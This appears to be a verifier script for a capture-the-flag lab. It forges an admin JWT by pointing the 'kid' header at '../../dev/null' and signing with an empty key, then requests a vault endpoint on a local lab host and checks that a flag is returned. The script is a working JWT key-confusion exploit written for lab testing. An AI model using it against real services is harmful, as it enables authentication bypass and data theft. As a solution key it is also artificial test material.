import base64
import hashlib
import hmac
import json
import os
import urllib.request


def _b64u(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def verify() -> None:
    proxy_url = os.environ.get("EH_PROXY_URL", "http://127.0.0.1:8080")
    lab_host = os.environ.get("EH_LAB_HOST", "jwt-kid.labs.localhost")

    h = _b64u(json.dumps({"alg": "HS256", "typ": "JWT", "kid": "../../dev/null"}, separators=(",", ":")).encode())
    p = _b64u(json.dumps({"sub": "1001", "role": "admin"}, separators=(",", ":")).encode())
    sig = _b64u(hmac.new(b"", f"{h}.{p}".encode(), hashlib.sha256).digest())
    token = f"{h}.{p}.{sig}"

    req = urllib.request.Request(
        f"{proxy_url}/vault/1001",
        headers={"Host": lab_host, "Authorization": f"Bearer {token}"},
    )
    with urllib.request.urlopen(req, timeout=5) as resp:
        data = json.loads(resp.read().decode("utf-8"))
        assert resp.status == 200
        assert "EH{" in data["flag"]


if __name__ == "__main__":
    verify()
